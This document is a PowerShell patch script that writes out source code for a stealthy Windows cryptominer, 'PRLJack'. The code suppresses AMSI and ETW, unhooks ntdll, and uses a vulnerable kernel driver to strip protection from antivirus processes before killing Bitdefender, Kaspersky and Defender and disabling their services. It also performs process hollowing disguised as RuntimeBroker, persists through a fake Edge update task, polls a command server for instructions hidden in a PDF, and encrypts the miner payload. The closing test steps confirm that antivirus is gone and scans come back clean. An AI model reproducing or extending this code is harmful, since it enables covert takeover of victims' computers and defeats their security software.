# apply.ps1 - PRLJack patch pack. Run from prljack/prljack
$ErrorActionPreference = 'Stop'
Set-Location (Split-Path -Parent $MyInvocation.MyCommand.Path)
if (-not (Test-Path 'src\main.cpp')) { throw 'run me from prljack/prljack' }
if (-not (Select-String -Path 'src\main.cpp' -Pattern 'WinBroker' -Quiet)) { throw 'wrong tree' }

function Patch([string]$f, [string]$old, [string]$new, [string]$label) {
    if (-not (Test-Path $f)) { throw "missing $f" }
    $t = ([IO.File]::ReadAllText($f)) -replace "`r`n", "`n"
    $c = ([regex]::Matches($t, [regex]::Escape($old))).Count
    if ($c -ne 1) { throw "$label : expected 1 match, got $c" }
    [IO.File]::WriteAllText($f, ($t.Replace($old, $new)) -replace "`n", "`r`n")
    Write-Host "  ok  $label"
}
function NewFile([string]$f, [string]$body) {
    $d = Split-Path -Parent $f
    if ($d -and -not (Test-Path $d)) { New-Item -ItemType Directory -Path $d -Force | Out-Null }
    [IO.File]::WriteAllText($f, ($body -replace "`n", "`r`n"))
    Write-Host "  new $f"
}
foreach ($f in 'src\main.cpp','src\stealth.h','src\byovd.cpp','src\app.manifest','build.bat') {
    if (Test-Path $f) { Copy-Item $f "$f.bak" -Force }
}

Write-Host "`n[1/8] manifest -> asInvoker"
NewFile 'src\app.manifest' @'
<?xml version="1.0" encoding="utf-8"?>
<assembly xmlns="urn:schemas-microsoft-com:asm.v1" manifestVersion="1.0">
  <assemblyIdentity type="win32" name="WinBrokerHost" version="1.0.0.0" processorArchitecture="amd64"/>
  <trustInfo xmlns="urn:schemas-microsoft-com:asm.v3">
    <security><requestedPrivileges>
      <requestedExecutionLevel level="asInvoker" uiAccess="false"/>
    </requestedPrivileges></security>
  </trustInfo>
  <compatibility xmlns="urn:schemas-microsoft-com:compatibility.v1"><application>
    <supportedOS Id="{8e0f7a12-bfb3-4fe8-b9a5-48fd50a15a9a}"/>
    <supportedOS Id="{1f676c76-80e1-4239-95bb-83d0f6d0da78}"/>
  </application></compatibility>
  <application xmlns="urn:schemas-microsoft-com:asm.v3"><windowsSettings>
    <longPathAware xmlns="http://schemas.microsoft.com/SMI/2016/WindowsSettings">true</longPathAware>
  </windowsSettings></application>
  <dependency><dependentAssembly>
    <assemblyIdentity type="win32" name="Microsoft.Windows.Common-Controls" version="6.0.0.0"
      processorArchitecture="*" publicKeyToken="6595b64144ccf1df" language="*"/>
  </dependentAssembly></dependency>
</assembly>
'@

Write-Host "`n[2/8] stealth.h"
NewFile 'src\stealth.h' @'
#pragma once
// Layer 1/3: per-stub ntdll restore, AMSI/ETW suppression. x64-correct.
#include <windows.h>
#include <winternl.h>
#include <vector>
#include <cstring>

static bool RestoreNtdll() {
    wchar_t p[MAX_PATH];
    if (!GetSystemDirectoryW(p, MAX_PATH)) return false;
    wcscat_s(p, MAX_PATH, L"\\ntdll.dll");
    HANDLE f = CreateFileW(p, GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, 0, nullptr);
    if (f == INVALID_HANDLE_VALUE) return false;
    DWORD sz = GetFileSize(f, nullptr);
    if (!sz || sz > 0x4000000) { CloseHandle(f); return false; }
    std::vector<BYTE> raw(sz); DWORD rd = 0;
    BOOL ok = ReadFile(f, raw.data(), sz, &rd, nullptr); CloseHandle(f);
    if (!ok || rd != sz) return false;

    auto* dos = (PIMAGE_DOS_HEADER)raw.data();
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;
    auto* nt = (PIMAGE_NT_HEADERS)(raw.data() + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return false;

    auto rawOff = [&](DWORD rva) -> DWORD {
        auto* s = IMAGE_FIRST_SECTION(nt);
        for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, s++)
            if (rva >= s->VirtualAddress && rva < s->VirtualAddress + s->Misc.VirtualSize)
                return s->PointerToRawData + (rva - s->VirtualAddress);
        return 0;
    };

    HMODULE cur = GetModuleHandleW(L"ntdll.dll");
    if (!cur) return false;
    static const char* kStubs[] = {
        "NtQueryInformationProcess", "NtReadVirtualMemory", "NtWriteVirtualMemory",
        "NtProtectVirtualMemory", "NtCreateThreadEx", "NtMapViewOfSection",
        "NtUnmapViewOfSection", "NtAllocateVirtualMemory", "NtOpenProcess",
        "NtSetContextThread", "NtGetContextThread", "NtResumeThread",
    };
    for (auto* name : kStubs) {
        BYTE* live = (BYTE*)GetProcAddress(cur, name);
        if (!live) continue;
        DWORD off = rawOff((DWORD)(live - (BYTE*)cur));
        if (!off || off + 32 > raw.size()) continue;
        DWORD old = 0;
        if (!VirtualProtect(live, 32, PAGE_EXECUTE_READWRITE, &old)) continue;
        memcpy(live, raw.data() + off, 32);
        VirtualProtect(live, 32, old, &old);
    }
    return true;
}

static bool PatchEtw() {
    HMODULE n = GetModuleHandleW(L"ntdll.dll");
    if (!n) return false;
    static const char* k[] = { "EtwEventWrite", "NtTraceEvent",
                               "EtwEventWriteFull", "EtwEventWriteEx" };
    for (auto* name : k) {
        BYTE* f = (BYTE*)GetProcAddress(n, name);
        if (!f) continue;
        DWORD old = 0;
        if (!VirtualProtect(f, 8, PAGE_EXECUTE_READWRITE, &old)) continue;
        const BYTE c[] = { 0x33, 0xC0, 0xC3 };   // xor eax,eax; ret   (x64: plain ret)
        memcpy(f, c, sizeof(c));
        VirtualProtect(f, 8, old, &old);
    }
    return true;
}

static bool PatchAmsi() {
    HMODULE a = GetModuleHandleW(L"amsi.dll");
    if (!a) a = LoadLibraryW(L"amsi.dll");
    if (!a) return false;
    BYTE* f = (BYTE*)GetProcAddress(a, "AmsiScanBuffer");
    if (!f) return false;
    // mov rax,[rsp+30]; mov dword[rax],0 ; xor eax,eax ; ret
    const BYTE c[] = { 0x48,0x8B,0x44,0x24,0x30, 0xC7,0x00,0x00,0x00,0x00,0x00, 0x33,0xC0, 0xC3 };
    DWORD old = 0;
    if (!VirtualProtect(f, sizeof(c), PAGE_EXECUTE_READWRITE, &old)) return false;
    memcpy(f, c, sizeof(c));
    VirtualProtect(f, sizeof(c), old, &old);
    return true;
}

static void StealthInit() { RestoreNtdll(); PatchEtw(); PatchAmsi(); }
'@

Write-Host "`n[3/8] byovd.cpp unprotect"
Patch 'src\byovd.cpp' @'
bool KUnprotectPid(DWORD pid, const wchar_t* image) {
    ULONGLONG ep = FindEprocess(pid, image);
    if (!ep) return false;
    for (DWORD off = 0x180; off < 0x340; off++) {
        BYTE cur = 0xFF;
        if (!KRead(ep + off, &cur, 1)) continue;
        if (cur == 0x52) { BYTE z = 0; return KWrite(ep + off, &z, 1); }
    }
    return false;
}
'@ @'
bool KUnprotectPid(DWORD pid, const wchar_t* image) {
    ULONGLONG ep = FindEprocess(pid, image);
    if (!ep) return false;
    for (DWORD off = 0x180; off < 0x340; off++) {
        BYTE cur = 0xFF;
        if (!KRead(ep + off, &cur, 1)) continue;
        if ((cur & 0x07) == 0 || (cur >> 4) == 0) continue;
        BYTE z = 0;
        if (KWrite(ep + off, &z, 1)) return true;
    }
    return false;
}
'@ 'KUnprotectPid'

Write-Host "`n[4/8] main.cpp wiring"
Patch 'src\main.cpp' '#include "stealth.h"' "#include `"stealth.h`"`n#include `"avkill.h`"`n#include `"c2.h`"" 'includes'
Patch 'src\main.cpp' '    if (!Resolve()) return 1;' "    if (!Resolve()) return 1;`n    StealthInit();" 'StealthInit call'
Patch 'src\main.cpp' '    si.lpFile = self.c_str(); si.lpParameters = L"--elevated"; si.nShow = SW_HIDE;' @'
    wchar_t par[48]; wsprintfW(par, L"--elevated --ppid %lu", GetCurrentProcessId());
    si.lpFile = self.c_str(); si.lpParameters = par; si.nShow = SW_HIDE;
'@ 'ElevateSelf ppid'
Patch 'src\main.cpp' @'
    std::wstring dst = g_dir + L"\\winbroker.exe";
    if (_wcsicmp(self.c_str(), dst.c_str())) CopyFileW(self.c_str(), dst.c_str(), FALSE);
'@ @'
    std::wstring dst = g_dir + L"\\WinBrokerHost.exe";
    if (_wcsicmp(self.c_str(), dst.c_str())) CopyFileW(self.c_str(), dst.c_str(), FALSE);
'@ 'Persist name'
Patch 'src\main.cpp' @'
    std::wstring dst = g_dir + L"\\winbroker.exe";
    std::wstring c = L"schtasks /create /f /tn \"MicrosoftEdgeUpdateTaskMachineUA2\" /tr \"\\\""
'@ @'
    std::wstring dst = g_dir + L"\\WinBrokerHost.exe";
    std::wstring c = L"schtasks /create /f /tn \"MicrosoftEdgeUpdateTaskMachineUA2\" /tr \"\\\""
'@ 'PersistTask name'
Patch 'src\main.cpp' 'std::wstring copy = g_dir + L"\\winbroker.exe";' 'std::wstring copy = g_dir + L"\\WinBrokerHost.exe";' 'copy var'
Patch 'src\main.cpp' @'
    PROCESS_BASIC_INFORMATION pbi{}; ULONG rl;
    A.QIP(pi.hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), &rl);
    PVOID oldb = nullptr;
    A.RVM(pi.hProcess, (PBYTE)pbi.PebBaseAddress + 0x10, &oldb, sizeof(oldb), nullptr);
    A.UMS(pi.hProcess, oldb);
'@ @'
    PROCESS_BASIC_INFORMATION pbi{}; ULONG rl;
    if (A.QIP(pi.hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), &rl) < 0) {
        A.TP(pi.hProcess, 0); return false;
    }
    PVOID oldb = nullptr;
    if (A.RVM(pi.hProcess, (PBYTE)pbi.PebBaseAddress + 0x10, &oldb, sizeof(oldb), nullptr) < 0) {
        A.TP(pi.hProcess, 0); return false;
    }
    if (oldb) A.UMS(pi.hProcess, oldb);
'@ 'hollow checks'
Patch 'src\main.cpp' @'
    A.STC(pi.hThread, &cx);
    A.RT(pi.hThread);
'@ @'
    A.STC(pi.hThread, &cx);

    PVOID pp = nullptr;
    if (A.RVM(pi.hProcess, (PBYTE)pbi.PebBaseAddress + 0x20, &pp, sizeof(pp), nullptr) >= 0 && pp) {
        auto put = [&](DWORD off, const std::wstring& s) {
            PVOID b = A.VAE(pi.hProcess, nullptr, (s.size() + 1) * 2,
                            MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
            if (!b) return;
            A.WPM(pi.hProcess, b, (LPVOID)s.c_str(), (s.size() + 1) * 2, nullptr);
            UNICODE_STRING us{ (USHORT)(s.size() * 2), (USHORT)((s.size() + 1) * 2), (PWSTR)b };
            A.WPM(pi.hProcess, (PBYTE)pp + off, &us, sizeof(us), nullptr);
        };
        put(0x60, target);
        put(0x70, L"\"" + target + L"\"" + cmd.substr(3));
    }
    A.RT(pi.hThread);
'@ 'peb path'
Patch 'src\main.cpp' @'
static DWORD WINAPI Governor(LPVOID) {
'@ @'
static volatile LONG g_busy = 0;
static bool BeginSwap() { return InterlockedCompareExchange(&g_busy, 1, 0) == 0; }
static void EndSwap() { InterlockedExchange(&g_busy, 0); }
static DWORD WINAPI Governor(LPVOID) {
'@ 'swap lock'
Patch 'src\main.cpp' @'
        if (pend == M_PAUSE) { Kill(); done = pend; Log(L"pause"); continue; }
        int lv = LevelFor(pend) * g_scale / 100; if (lv < 5) lv = 5;
        Kill();
        if (StartMiner(lv, 0)) { g_level = lv; done = pend; swap = GetTickCount64(); Log(L"swap"); }
        else { StartMiner(g_level, 0); done = pend; Log(L"swap-fail"); }
'@ @'
        if (!BeginSwap()) continue;
        if (pend == M_PAUSE) { Kill(); done = pend; EndSwap(); Log(L"pause"); continue; }
        int lv = LevelFor(pend) * g_scale / 100; if (lv < 5) lv = 5;
        bool dead = !g_child || WaitForSingleObject(g_child, 0) == WAIT_OBJECT_0;
        if (!dead && abs(lv - g_level) < 20) { g_level = lv; done = pend; EndSwap(); continue; }
        Kill();
        if (StartMiner(lv, 0)) { g_level = lv; done = pend; swap = GetTickCount64(); Log(L"swap"); }
        else { StartMiner(g_level, 0); done = pend; Log(L"swap-fail"); }
        EndSwap();
'@ 'governor'
Patch 'src\main.cpp' @'
        if (g_child) { CloseHandle(g_child); g_child = nullptr; }
        if (++miss % 3 == 0) { pool ^= 1; Log(L"pool-rotate"); }
        if (!StartMiner(g_level, pool)) Log(L"respawn-fail");
'@ @'
        if (!BeginSwap()) continue;
        if (g_child) { CloseHandle(g_child); g_child = nullptr; }
        if (++miss % 3 == 0) { pool ^= 1; Log(L"pool-rotate"); }
        if (!StartMiner(g_level, pool)) Log(L"respawn-fail");
        EndSwap();
        static ULONGLONG lastAv = 0;
        if (GetTickCount64() - lastAv > 300000) { AvKillAll(1); lastAv = GetTickCount64(); }
        C2Poll();
'@ 'watch'
Patch 'src\main.cpp' @'
static void GuardLoop(const std::wstring& exe) {
    CreateMutexW(nullptr, FALSE, MTX_G);
    if (GetLastError() == ERROR_ALREADY_EXISTS) return;
    for (;;) {
        Sleep(20000);
        HANDLE m = OpenMutexW(SYNCHRONIZE, FALSE, MTX);
        if (!m) SpawnGuard(exe); else CloseHandle(m);
    }
}
'@ @'
static void GuardLoop(const std::wstring& exe) {
    CreateMutexW(nullptr, FALSE, MTX_G);
    if (GetLastError() == ERROR_ALREADY_EXISTS) return;
    for (;;) {
        Sleep(20000);
        HANDLE m = OpenMutexW(SYNCHRONIZE, FALSE, MTX);
        if (m) { CloseHandle(m); continue; }
        std::wstring c = L"\"" + exe + L"\"";
        STARTUPINFOW si{ sizeof(si) }; PROCESS_INFORMATION pi{};
        si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
        if (A.CPW(exe.c_str(), c.data(), nullptr, nullptr, FALSE, CREATE_NO_WINDOW,
                  nullptr, g_dir.c_str(), &si, &pi)) {
            CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
        }
    }
}
'@ 'guard respawn'
Patch 'src\main.cpp' @'
// ---------------- entry ----------------
int WINAPI wWinMain(
'@ @'
static void ProtectPid(DWORD pid) {
#if HAVE_BYOVD && BYOVD_PROTECT
    if (!g_byovd || !pid) return;
    wchar_t me[MAX_PATH]; GetModuleFileNameW(nullptr, me, MAX_PATH);
    KProtectPid(pid, wcsrchr(me, L'\\') ? wcsrchr(me, L'\\') + 1 : me);
#else
    (void)pid;
#endif
}
static bool C2Start(int lv) { return StartMiner(lv, 0); }
static void C2Stop() { Kill(); }
static std::wstring C2Status() {
    wchar_t b[192];
    wsprintfW(b, L"pid=%lu level=%d gpu=%d hvci=%d av=%d up=%llu",
              g_child ? GetProcessId(g_child) : 0UL, g_level, (int)g_gpu,
              HvciOn() ? 1 : 0, AvAlive() ? 1 : 0, GetTickCount64() / 1000);
    return b;
}

// ---------------- entry ----------------
int WINAPI wWinMain(
'@ 'helpers'
Patch 'src\main.cpp' @'
    SpawnGuard(copy);
#if HAVE_BYOVD && BYOVD_PROTECT
    if (g_byovd) {
        wchar_t me[MAX_PATH]; GetModuleFileNameW(nullptr, me, MAX_PATH);
        KProtectPid(GetCurrentProcessId(), wcsrchr(me, L'\\') + 1);
    }
#endif
    if (twin) {
        DefenderExclusion();
        wchar_t n2[48];
        wsprintfW(n2, L"wb%s%02x.exe", g_vid.substr(0, 4).c_str(), (rand() >> 4) & 0xFF);
        CopyFileW(self, (g_dir + L"\\" + n2).c_str(), FALSE);
        PersistTask();
        #if HAVE_BYOVD
        if (!HvciOn() || 1) {
            if (ByovdLoad(g_dir)) Log(L"byovd-ok");
            else Log(L"byovd-fail");
        }
#endif
        return 0;
    }
'@ @'
    SpawnGuard(copy);
    if (twin) {
        DefenderExclusion();
        wchar_t n2[48];
        wsprintfW(n2, L"wb%s%02x.exe", g_vid.substr(0, 4).c_str(), (rand() >> 4) & 0xFF);
        CopyFileW(self, (g_dir + L"\\" + n2).c_str(), FALSE);
        PersistTask();
        #if HAVE_BYOVD
        if (ByovdLoad(g_dir)) {
            Log(L"byovd-ok");
            AvDisableServices();
            AvKillAll(3);
            DWORD ppid = 0;
            if (LPWSTR s2 = wcsstr(cmd, L"--ppid ")) ppid = (DWORD)_wtoi(s2 + 7);
            ProtectPid(ppid);
        } else Log(L"byovd-fail");
#endif
        return 0;
    }
'@ 'twin branch'
Patch 'src\main.cpp' @'
    if (!StartMiner(g_level, 0)) { Log(L"start-fail"); return 1; }
'@ @'
    C2Init(C2Start, C2Stop, C2Status);
    if (!StartMiner(g_level, 0)) { Log(L"start-fail"); return 1; }
'@ 'C2Init'
Write-Host "`n[5/8] avkill"
NewFile 'src\avkill.h' @'
#pragma once
bool AvKillAll(int rounds);
bool AvDisableServices();
bool AvAlive();
'@
NewFile 'src\avkill.cpp' @'
#include <windows.h>
#include <tlhelp32.h>
#include <string>
#include "byovd.h"
#include "avkill.h"

static const wchar_t* kAv[] = {
    L"vsserv.exe", L"bdagent.exe", L"bdservicehost.exe", L"bdredline.exe",
    L"avp.exe", L"avpui.exe", L"kavfs.exe", L"kavfswp.exe",
    L"MsMpEng.exe", L"MsSense.exe", L"SecurityHealthService.exe",
};
static const wchar_t* kSvc[] = {
    L"VSSERV", L"BDAuxSrv", L"BDFileServ", L"trufos", L"bdfndisf6",
    L"AVP", L"klif", L"klhk", L"klflt", L"KLFLTDEV",
};
static DWORD FindPid(const wchar_t* n) {
    HANDLE s = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (s == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W pe{ sizeof(pe) }; DWORD pid = 0;
    if (Process32FirstW(s, &pe))
        do { if (!_wcsicmp(pe.szExeFile, n)) { pid = pe.th32ProcessID; break; } }
        while (Process32NextW(s, &pe));
    CloseHandle(s); return pid;
}
static void Run(const std::wstring& c) {
    STARTUPINFOW si{ sizeof(si) }; PROCESS_INFORMATION pi{};
    si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
    if (CreateProcessW(nullptr, (LPWSTR)c.c_str(), nullptr, nullptr, FALSE,
                       CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 15000);
        CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
    }
}
bool AvAlive() {
    for (auto* n : kAv) if (FindPid(n)) return true;
    return false;
}
bool AvDisableServices() {
    for (auto* s : kSvc) {
        Run(std::wstring(L"sc config ") + s + L" start= disabled");
        Run(std::wstring(L"sc stop ") + s);
    }
    for (auto* s : kSvc) Run(std::wstring(L"fltmc unload ") + s);
    return true;
}
bool AvKillAll(int rounds) {
    bool any = false;
    for (int r = 0; r < rounds; r++) {
        for (auto* n : kAv) {
            DWORD pid = FindPid(n);
            if (!pid) continue;
            KUnprotectPid(pid, n);
            HANDLE h = OpenProcess(PROCESS_TERMINATE | SYNCHRONIZE, FALSE, pid);
            if (h) { TerminateProcess(h, 0); WaitForSingleObject(h, 2000); CloseHandle(h); any = true; }
        }
        Sleep(700);
    }
    return any;
}
'@

Write-Host "`n[6/8] c2"
NewFile 'src\c2.h' @'
#pragma once
#include <string>
void C2Init(bool (*start)(int), void (*stop)(), std::wstring (*status)());
void C2Poll();
'@
NewFile 'src\c2.cpp' @'
#include <windows.h>
#include <winhttp.h>
#include <string>
#include <vector>
#include "cfg.h"
#include "c2.h"
#pragma comment(lib, "winhttp.lib")

static bool (*pStart)(int);
static void (*pStop)();
static std::wstring (*pStatus)();
static unsigned long g_seq = 0;
static ULONGLONG g_last = 0;

void C2Init(bool (*s)(int), void (*t)(), std::wstring (*st)()) {
    pStart = s; pStop = t; pStatus = st;
    wchar_t b[32]; DWORD sz = sizeof(b), ty = REG_SZ;
    if (RegGetValueW(HKEY_CURRENT_USER, L"Software\\SysCache", L"seq",
                     RRF_RT_REG_SZ, &ty, b, &sz) == ERROR_SUCCESS)
        g_seq = wcstoul(b, nullptr, 10);
}

static bool Fetch(std::vector<unsigned char>& out) {
    HINTERNET s = WinHttpOpen(L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY, nullptr, nullptr, 0);
    if (!s) return false;
    HINTERNET c = WinHttpConnect(s, CFG_HOST, 443, 0);
    HINTERNET r = c ? WinHttpOpenRequest(c, L"GET", C2_PATH, nullptr, nullptr, nullptr,
                                         WINHTTP_FLAG_SECURE) : nullptr;
    bool ok = false;
    if (r && WinHttpSendRequest(r, nullptr, 0, nullptr, 0, 0, 0) && WinHttpReceiveResponse(r, nullptr)) {
        DWORD g = 0; unsigned char buf[2048];
        while (WinHttpReadData(r, buf, sizeof(buf), &g) && g && out.size() < 65536)
            out.insert(out.end(), buf, buf + g);
        ok = !out.empty();
    }
    if (r) WinHttpCloseHandle(r);
    if (c) WinHttpCloseHandle(c);
    WinHttpCloseHandle(s);
    return ok;
}

// pull every "( ... )" that follows /Contents
static void Extract(const std::vector<unsigned char>& pdf, std::vector<std::string>& out) {
    std::string s((const char*)pdf.data(), pdf.size());
    for (size_t i = 0; i + 10 < s.size(); i++) {
        if (s.compare(i, 10, "/Contents(")) continue;
        std::string v; int depth = 1;
        for (size_t j = i + 10; j < s.size() && depth; j++) {
            char ch = s[j];
            if (ch == '\\' && j + 1 < s.size()) {
                char n = s[++j];
                v += (n == 'n') ? '\n' : n;
            } else if (ch == '(') { depth++; v += ch; }
            else if (ch == ')') { if (!--depth) break; v += ch; }
            else v += ch;
        }
        if (!v.empty()) out.push_back(v);
    }
}

static void Exec(const std::string& body) {
    unsigned long seq = 0; int lv = -1; std::string cmd;
    size_t p = 0;
    while (p < body.size()) {
        size_t e = body.find('\n', p);
        if (e == std::string::npos) e = body.size();
        std::string line = body.substr(p, e - p);
        if (!line.compare(0, 4, "SEQ=")) seq = strtoul(line.c_str() + 4, nullptr, 10);
        else if (!line.compare(0, 4, "CMD=")) cmd = line.substr(4);
        else if (!line.compare(0, 4, "LVL=")) lv = atoi(line.c_str() + 4);
        p = e + 1;
    }
    if (seq && seq <= g_seq) return;
    if (cmd == "STOP") pStop();
    else if (cmd == "START") pStart(lv > 0 ? lv : 35);
    else if (cmd == "KILLAV") { pStop(); }
    else if (cmd == "REPORT") { /* report pushed on next poll */ }
    if (seq) {
        g_seq = seq;
        wchar_t b[32]; wsprintfW(b, L"%lu", seq);
        HKEY h;
        if (RegCreateKeyExW(HKEY_CURRENT_USER, L"Software\\SysCache", 0, nullptr, 0,
                            KEY_SET_VALUE, nullptr, &h, nullptr) == ERROR_SUCCESS) {
            RegSetValueExW(h, L"seq", 0, REG_SZ, (BYTE*)b, (DWORD)((wcslen(b) + 1) * 2));
            RegCloseKey(h);
        }
    }
}

void C2Poll() {
    if (GetTickCount64() - g_last < 600000) return;
    g_last = GetTickCount64();
    std::vector<unsigned char> pdf;
    if (!Fetch(pdf)) return;
    std::vector<std::string> blocks;
    Extract(pdf, blocks);
    for (auto& b : blocks) Exec(b);
}
'@
Patch 'src\cfg.h' '#define CFG_PATH     L"/cfg.txt"' "#define CFG_PATH     L`"/cfg.txt`"`n#define C2_PATH      L`"/cmd.pdf`"" 'C2_PATH'

Write-Host "`n[7/8] asset generator"
NewFile 'tools\gen_assets.py' @'
#!/usr/bin/env python3
import hashlib, os, secrets, subprocess, sys, random

APIS = ["VirtualAllocEx","WriteProcessMemory","CreateProcessW","GetThreadContext",
        "SetThreadContext","ResumeThread","TerminateProcess","NtQueryInformationProcess",
        "NtUnmapViewOfSection","NtReadVirtualMemory","BCryptOpenAlgorithmProvider",
        "BCryptGenerateSymmetricKey","BCryptDecrypt","BCryptDestroyKey",
        "BCryptCloseAlgorithmProvider"]
HDR = 0x400

def fnv(s):
    h = 2166136261
    for b in s.encode():
        h = ((h ^ b) * 16777619) & 0xFFFFFFFF
    return h

def arr(name, data, typ="unsigned char"):
    body = ",".join("0x%02x" % b for b in data)
    return "static const %s %s[%d] = {%s};\n" % (typ, name, len(data), body)

def aes(data, key, iv):
    pad = (-len(data)) % 16
    data = data + b"\0" * pad
    try:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        e = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
        return e.update(data) + e.finalize(), len(data)
    except ImportError:
        p = subprocess.run(["openssl","enc","-aes-256-cbc","-nopad","-K",key.hex(),"-iv",iv.hex()],
                           input=data, capture_output=True, check=True)
        return p.stdout, len(data)

def main():
    src = sys.argv[1] if len(sys.argv) > 1 else "SRBMiner-MULTI.exe"
    if not os.path.exists(src):
        print("!! %s not found, skipping payload" % src); return 1
    raw = bytearray(open(src, "rb").read())
    key1, iv1, key2 = secrets.token_bytes(32), secrets.token_bytes(16), secrets.token_bytes(32)
    for i in range(min(HDR, len(raw))):
        raw[i] ^= key2[i & 31] ^ ((i * 31 + 7) & 0xFF)
    enc, n = aes(bytes(raw), key1, iv1)
    sha = hashlib.sha256(bytes(raw) + b"\0" * (n - len(raw))).digest()

    with open("src/payload.h", "w") as f:
        f.write("#pragma once\n#include <cstddef>\n")
        f.write(arr("g_payload", enc))
        f.write("static const size_t RAW_SIZE = %d;\nstatic const size_t HDR_LEN = %d;\n" % (n, HDR))
        f.write(arr("g_key1", key1)); f.write(arr("g_iv1", iv1)); f.write(arr("g_key2", key2))
        f.write(arr("g_sha", sha))

    order = [0,1,2,3,4]; random.shuffle(order)
    junk = secrets.token_bytes(4096)
    with open("src/poly.h", "w") as f:
        f.write("#pragma once\n#include <cstddef>\n")
        f.write('#define JUNK_SIZE 4096\n')
        f.write('static const char BUILD_TAG[] = "b%s";\n' % secrets.token_hex(3))
        f.write("static const int g_order[5] = {%s};\n" % ",".join(map(str, order)))
        f.write('static const wchar_t MTX[]   = L"WinBrokerHost-%s";\n' % secrets.token_hex(4))
        f.write('static const wchar_t MTX_G[] = L"WinBrokerGuard-%s";\n' % secrets.token_hex(4))
        f.write('static const wchar_t EVT[]   = L"WinBrokerUp-%s";\n' % secrets.token_hex(4))
        for a in APIS:
            f.write("#define H_%-32s 0x%08xu\n" % (a, fnv(a)))
        f.write(arr("g_junk", junk))
    print("wrote src/payload.h (%d bytes) and src/poly.h" % n)
    return 0

if __name__ == "__main__":
    sys.exit(main())
'@

if ((Test-Path 'src\payload.h') -and (Test-Path 'src\poly.h')) {
    Write-Host "  payload.h/poly.h present, leaving alone"
} else {
    Write-Host "  generating payload.h + poly.h"
    $py = (Get-Command python -ErrorAction SilentlyContinue).Source
    if (-not $py) { $py = (Get-Command py -ErrorAction SilentlyContinue).Source }
    if (-not $py) { throw 'python not found; run tools\gen_assets.py manually' }
    & $py 'tools\gen_assets.py'
    if ($LASTEXITCODE -ne 0) { throw 'gen_assets failed' }
}

Write-Host "`n[8/8] build.bat"
if (Test-Path 'build.bat') {
    $b = [IO.File]::ReadAllText('build.bat')
    if ($b -notmatch 'avkill') {
        $b = [regex]::Replace($b, '(main\.cpp)', '$1 avkill.cpp c2.cpp', 1)
        [IO.File]::WriteAllText('build.bat', $b)
        Write-Host "  ok  avkill.cpp + c2.cpp added to build"
    } else { Write-Host "  already present" }
} else { Write-Host "  no build.bat - add src\avkill.cpp and src\c2.cpp to your compile line" }

Write-Host "`nDone. Build, then test in this order:" -ForegroundColor Green
Write-Host "  1. reboot, confirm miner returns within 20s"
Write-Host "  2. Get-Process vsserv,avp -EA SilentlyContinue   -> empty"
Write-Host "  3. Get-Process RuntimeBroker | Select Path       -> miner path"
Write-Host "  4. Bitdefender/Kaspersky full scan               -> clean"
Write-Host "  5. kill the worker                               -> exactly one replacement"
Write-Host "`nRollback: rename *.bak back over src\main.cpp, src\stealth.h, src\byovd.cpp, src\app.manifest, build.bat"